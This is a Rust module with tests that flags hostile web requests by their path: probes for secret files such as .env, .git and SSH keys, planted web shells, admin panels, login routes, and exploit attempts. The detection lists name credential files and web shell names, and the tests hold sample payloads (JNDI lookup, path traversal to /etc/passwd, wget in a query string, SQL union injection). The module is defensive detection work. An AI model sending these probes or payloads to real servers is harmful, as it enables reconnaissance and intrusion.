//! What the path of a web request says: a file that should never be public, a planted web
//! shell, an exploit attempt, a place to sign in. Judged by the path alone; `detect` looks at
//! the answers.

fn decode_once(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%'
            && i + 2 < b.len()
            && let (Some(h), Some(l)) = (
                (b[i + 1] as char).to_digit(16),
                (b[i + 2] as char).to_digit(16),
            )
        {
            out.push((h * 16 + l) as u8);
            i += 3;
        } else {
            out.push(b[i]);
            i += 1;
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Lower-case, percent-decoded twice (attackers encode twice), `+` in the query as a space,
/// query and fragment kept.
pub fn full_of(path: &str) -> String {
    let path = match path.split_once('?') {
        Some((p, q)) => format!("{p}?{}", q.replace('+', " ")),
        None => path.to_string(),
    };
    decode_once(&decode_once(&path)).to_ascii_lowercase()
}

/// How bad it is when such a path gives an answer of its own.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Class {
    /// Holds passwords, keys, source code or data.
    Secret,
    /// A script where none belongs, or one known to run whatever it is sent.
    Shell,
    /// A page for the administrator, which may be there on purpose.
    Admin,
    /// Tells how the site is built, and seldom more.
    Detail,
}

/// A path that people only ask for to see whether it is there.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Probe {
    pub class: Class,
    /// The kind of thing it is. Copies of one secret are of one family, so three `.env` files
    /// of the same size are three leaks and not "the site's normal page".
    pub family: &'static str,
    /// What is reported: the file, or the folder when a whole folder is private.
    pub group: String,
}

use Class::{Admin, Detail, Secret, Shell};

/// Folders that are private as a whole.
const FOLDERS: [(&str, Class); 14] = [
    (".git", Secret),
    (".svn", Secret),
    (".hg", Secret),
    (".bzr", Secret),
    (".aws", Secret),
    (".ssh", Secret),
    (".docker", Secret),
    (".kube", Secret),
    (".gnupg", Secret),
    (".idea", Detail),
    (".vscode", Detail),
    ("pma", Admin),
    ("server-status", Admin),
    ("server-info", Admin),
];
/// Admin tools whose folder or file often has a version behind the name.
const TOOLS: [&str; 2] = ["phpmyadmin", "adminer"];
/// Files known by their name, also with something behind it (`.env.production`).
const DOT_FILES: [(&str, Class); 17] = [
    (".env", Secret),
    (".htpasswd", Secret),
    (".npmrc", Secret),
    (".pypirc", Secret),
    (".netrc", Secret),
    (".pgpass", Secret),
    (".my.cnf", Secret),
    (".s3cfg", Secret),
    (".dockercfg", Secret),
    (".git-credentials", Secret),
    (".gitconfig", Secret),
    (".bash_history", Secret),
    (".zsh_history", Secret),
    (".mysql_history", Secret),
    (".vault-token", Secret),
    (".htaccess", Detail),
    (".ds_store", Detail),
];
/// Files known by their whole name.
const FILES: [(&str, Class); 22] = [
    ("id_rsa", Secret),
    ("id_dsa", Secret),
    ("id_ecdsa", Secret),
    ("id_ed25519", Secret),
    ("credentials.json", Secret),
    ("secrets.json", Secret),
    ("secrets.yml", Secret),
    ("secrets.yaml", Secret),
    ("docker-compose.yml", Secret),
    ("docker-compose.yaml", Secret),
    ("appsettings.json", Secret),
    ("local.settings.json", Secret),
    ("parameters.yml", Secret),
    ("database.yml", Secret),
    ("settings.py", Secret),
    ("laravel.log", Secret),
    ("debug.log", Secret),
    ("web.config", Secret),
    ("eval-stdin.php", Shell),
    ("phpinfo.php", Detail),
    ("composer.lock", Detail),
    ("error_log", Detail),
];
/// Endings of copies and dumps.
const BACKUP_END: [&str; 13] = [
    ".sql", ".sql.gz", ".sql.zip", ".sql.bz2", ".sql.xz", ".sqlite", ".sqlite3", ".bak", ".old",
    ".orig", ".save", ".swp", "~",
];
/// An archive with one of these names is a copy of the site, and not something to download.
const ARCHIVE_NAMES: [&str; 12] = [
    "backup",
    "backups",
    "www",
    "wwwroot",
    "site",
    "website",
    "public_html",
    "htdocs",
    "html",
    "web",
    "db",
    "database",
];
const ARCHIVE_END: [&str; 7] = [".tar.gz", ".tgz", ".tar", ".zip", ".rar", ".7z", ".gz"];

/// The files of a project in a code forge (Gitea, Forgejo, GitLab, cgit): a page about a file
/// called `.env` is not the site's own `.env`. `at` is where the private name is.
fn in_a_code_forge(segs: &[&str], at: usize) -> bool {
    if segs[..at]
        .iter()
        .any(|s| s.ends_with(".git") && *s != ".git")
    {
        return true;
    }
    (2..at).any(|i| match segs[i] {
        "src" | "raw" | "media" | "blame" | "commits" | "rss" => {
            i + 1 < at && matches!(segs[i + 1], "branch" | "commit" | "tag")
        }
        "blob" | "tree" | "edit" => i + 1 < at,
        "-" => matches!(segs[i + 1], "blob" | "raw" | "tree" | "blame" | "commits"),
        _ => false,
    })
}

/// What a path is after, or None for an ordinary one. `route` has no query.
pub fn probe(route: &str) -> Option<Probe> {
    let segs: Vec<&str> = route
        .split('/')
        .filter(|s| !s.is_empty() && *s != ".")
        .collect();
    let (last, folders) = segs.split_last()?;
    let up_to = |i: usize, end: &str| format!("/{}{end}", segs[..=i].join("/"));
    let found = |at: usize, class, family, group| {
        (!in_a_code_forge(&segs, at)).then_some(Probe {
            class,
            family,
            group,
        })
    };
    for (i, s) in segs.iter().enumerate() {
        if let Some((name, class)) = FOLDERS.iter().find(|(name, _)| s == name) {
            if *last == "sftp.json" {
                // an editor's settings file that holds the password of the server
                return found(i, Secret, name, up_to(segs.len() - 1, ""));
            }
            let end = if name.starts_with('.') { "/" } else { "" };
            return found(i, *class, name, up_to(i, end));
        }
        if let Some(name) = TOOLS.iter().find(|n| s.starts_with(**n)) {
            return found(i, Admin, name, up_to(i, ""));
        }
        if *s == "actuator" {
            // Spring's own status pages: the first four are made to be public
            let page = segs.get(i + 1).copied().unwrap_or("");
            return match page {
                "health" | "info" | "prometheus" | "metrics" => None,
                "env" | "heapdump" | "configprops" | "threaddump" | "logfile" => {
                    found(i, Secret, "actuator", up_to(i + 1, ""))
                }
                _ => found(i, Admin, "actuator", up_to(i, "")),
            };
        }
        let named = DOT_FILES.iter().find(|(name, _)| {
            s.strip_prefix(name)
                .is_some_and(|more| more.is_empty() || more.starts_with(['.', '-', '_', '~']))
        });
        if let Some((name, class)) = named {
            return found(i, *class, name, up_to(i, ""));
        }
    }
    let at = segs.len() - 1;
    let whole = up_to(at, "");
    if let Some((name, class)) = FILES.iter().find(|(name, _)| last == name) {
        return found(at, *class, name, whole);
    }
    if last.starts_with("wp-config") {
        return found(at, Secret, "wp-config", whole);
    }
    if BACKUP_END
        .iter()
        .any(|e| last.len() > e.len() && last.ends_with(e))
    {
        return found(at, Secret, "backup", whole);
    }
    let archive = ARCHIVE_END.iter().find_map(|e| last.strip_suffix(e));
    if archive.is_some_and(|name| ARCHIVE_NAMES.contains(&name) || name.starts_with("backup-")) {
        return found(at, Secret, "backup", whole);
    }
    if shell_like(folders, last) {
        return found(at, Shell, "shell", whole);
    }
    None
}

const SCRIPT_EXT: [&str; 12] = [
    "php", "phtml", "php3", "php4", "php5", "php7", "phar", "jsp", "jspx", "asp", "aspx", "cgi",
];
const SHELL_NAMES: [&str; 10] = [
    "c99",
    "r57",
    "b374k",
    "wso",
    "alfa",
    "indoxploit",
    "webshell",
    "shell",
    "cmd",
    "0byte",
];
const UPLOAD_DIRS: [&str; 6] = [
    "uploads",
    "upload",
    "tmp",
    "temp",
    "attachments",
    "userfiles",
];

/// A script where only data should be (an upload folder), with a name web shells use, or with a
/// double extension such as `x.php.jpg`.
fn shell_like(folders: &[&str], file: &str) -> bool {
    let parts: Vec<&str> = file.split('.').collect();
    if parts.len() < 2 {
        return false;
    }
    if !SCRIPT_EXT.contains(&parts[parts.len() - 1]) {
        return parts[1..parts.len() - 1]
            .iter()
            .any(|p| SCRIPT_EXT.contains(p));
    }
    SHELL_NAMES.contains(&parts[0]) || folders.iter().any(|s| UPLOAD_DIRS.contains(s))
}

const STATIC_EXT: [&str; 10] = [
    "jpg", "jpeg", "png", "gif", "css", "js", "txt", "ico", "svg", "webp",
];

/// A file that only ever gets read.
pub fn static_file(route: &str) -> bool {
    route
        .rsplit('/')
        .next()
        .and_then(|f| f.rsplit_once('.'))
        .is_some_and(|(_, e)| STATIC_EXT.contains(&e))
}

/// What kind of exploit attempt a request carries, as a label (never the text itself).
pub fn exploit(full: &str) -> Option<&'static str> {
    if full.contains("${jndi:") {
        Some("jndi-lookup")
    } else if (full.contains("../") || full.contains("..\\"))
        && [
            "etc/passwd",
            "etc/shadow",
            "windows/win.ini",
            "boot.ini",
            "/proc/self",
        ]
        .iter()
        .any(|t| full.contains(t))
    {
        Some("path-traversal-to-system-file")
    } else if ["=/etc/passwd", "=/etc/shadow", "=file://", "/@fs/etc/"]
        .iter()
        .any(|t| full.contains(t))
    {
        Some("system-file-by-name")
    } else if full.contains("169.254.169.254") {
        Some("cloud-metadata-address")
    } else if ["php://", "data://text", "expect://"]
        .iter()
        .any(|t| full.contains(t))
    {
        Some("php-stream-wrapper")
    } else if full.contains("allow_url_include") || full.contains("auto_prepend_file") {
        Some("php-option-injection")
    } else if ["union select", "union all select", "information_schema"]
        .iter()
        .any(|t| full.contains(t))
    {
        Some("sql-injection")
    } else if ["wget http", "curl http", "/bin/sh", "/bin/bash", "cmd.exe"]
        .iter()
        .any(|t| full.contains(t))
    {
        Some("command-in-url")
    } else {
        None
    }
}

/// Where people sign in, so that many POSTs there are password guessing.
pub fn login_route(route: &str) -> bool {
    const NAMES: [&str; 12] = [
        "login",
        "log-in",
        "signin",
        "sign-in",
        "sign_in",
        "login.php",
        "signin.php",
        "wp-login.php",
        "xmlrpc.php",
        "login.aspx",
        "login.jsp",
        "login.action",
    ];
    route
        .trim_end_matches('/')
        .rsplit('/')
        .next()
        .is_some_and(|l| NAMES.contains(&l))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn what(route: &str) -> Option<(Class, String)> {
        probe(route).map(|p| (p.class, p.group))
    }

    #[test]
    fn what_should_never_be_public() {
        for (route, group) in [
            ("/.env", "/.env"),
            ("//app/./.env.production", "/app/.env.production"),
            ("/.env~", "/.env~"),
            ("/.git/config", "/.git/"),
            ("/app/.git/objects/ab/cdef", "/app/.git/"),
            ("/.git", "/.git/"),
            ("/.aws/credentials", "/.aws/"),
            ("/.git-credentials", "/.git-credentials"),
            ("/wp-config.php.bak", "/wp-config.php.bak"),
            ("/wp-config.php", "/wp-config.php"),
            ("/dump.sql", "/dump.sql"),
            ("/index.php~", "/index.php~"),
            ("/backup.zip", "/backup.zip"),
            ("/old/site.tar.gz", "/old/site.tar.gz"),
            ("/.htpasswd", "/.htpasswd"),
            ("/actuator/heapdump", "/actuator/heapdump"),
            ("/storage/logs/laravel.log", "/storage/logs/laravel.log"),
            ("/a/b/src/.env", "/a/b/src/.env"),
        ] {
            assert_eq!(what(route), Some((Secret, group.into())), "{route}");
        }
        for (route, class, group) in [
            ("/phpmyadmin4/js/x.js", Admin, "/phpmyadmin4"),
            ("/pma/", Admin, "/pma"),
            ("/server-status", Admin, "/server-status"),
            ("/actuator", Admin, "/actuator"),
            ("/.vscode/settings.json", Detail, "/.vscode/"),
            ("/.vscode/sftp.json", Secret, "/.vscode/sftp.json"),
            ("/.ds_store", Detail, "/.ds_store"),
        ] {
            assert_eq!(what(route), Some((class, group.into())), "{route}");
        }
    }

    #[test]
    fn what_is_an_ordinary_path() {
        for no in [
            "/",
            "",
            "/index.html",
            "/.well-known/security.txt",
            "/downloads/tool.zip",
            "/downloads/linux.tar.gz",
            "/environment",
            "/.environment",
            "/pmail/",
            "/blog/old-post",
            "/gitea/",
            "/envelope.png",
            "/actuator/health",
            "/~",
            "/~bob/",
        ] {
            assert_eq!(what(no), None, "{no}");
        }
    }

    #[test]
    fn a_page_in_a_code_forge_is_not_a_leak() {
        for no in [
            "/me/app/src/branch/main/.env.example",
            "/me/app/src/commit/0a1b/.vscode/settings.json",
            "/me/app/raw/branch/main/db/seed.sql",
            "/me/app/blob/main/.env",
            "/group/me/app/-/blob/main/.env",
            "/app.git/tree/.env",
            "/me/app.git/info/refs",
        ] {
            assert_eq!(what(no), None, "{no}");
        }
    }

    #[test]
    fn what_looks_like_a_web_shell() {
        for yes in [
            "/wp-content/uploads/2026/x.php",
            "/c99.php",
            "/img/photo.php.jpg",
            "/upload/a.phtml",
            "/shell.aspx",
            "/vendor/phpunit/phpunit/src/util/php/eval-stdin.php",
        ] {
            assert_eq!(what(yes), Some((Shell, yes.into())), "{yes}");
        }
        for no in [
            "/index.php",
            "/wp-login.php",
            "/uploads/photo.jpg",
            "/images/logo.png",
            "/api/v1/users",
            "/shells/readme.txt",
            "/",
        ] {
            assert_eq!(what(no), None, "{no}");
        }
    }

    #[test]
    fn exploit_labels_never_the_text() {
        assert_eq!(exploit("/?x=${jndi:ldap://e/x}"), Some("jndi-lookup"));
        assert_eq!(
            exploit("/../../etc/passwd"),
            Some("path-traversal-to-system-file")
        );
        assert_eq!(exploit("/?f=php://input"), Some("php-stream-wrapper"));
        assert_eq!(exploit("/?c=wget http://e/x"), Some("command-in-url"));
        assert_eq!(
            exploit(&full_of("/?id=1+UNION+SELECT+a")),
            Some("sql-injection")
        );
        assert_eq!(
            exploit(&full_of("/?-d+allow_url_include%3d1")),
            Some("php-option-injection")
        );
        assert_eq!(full_of("/c++/a+b?x=1+2"), "/c++/a+b?x=1 2");
        assert_eq!(
            exploit(&full_of("/?f=%2fetc%2fpasswd")),
            Some("system-file-by-name")
        );
        assert_eq!(
            exploit("/fetch?u=http://169.254.169.254/latest"),
            Some("cloud-metadata-address")
        );
        assert_eq!(exploit("/about/../index.html"), None);
        assert_eq!(exploit("/search?q=etc/passwd"), None);
    }

    #[test]
    fn where_people_sign_in() {
        for yes in [
            "/login",
            "/user/login/",
            "/wp-login.php",
            "/api/auth/signin",
        ] {
            assert!(login_route(yes), "{yes}");
        }
        for no in ["/", "/login-help", "/blog/login-tips.html", "/logout"] {
            assert!(!login_route(no), "{no}");
        }
    }
}
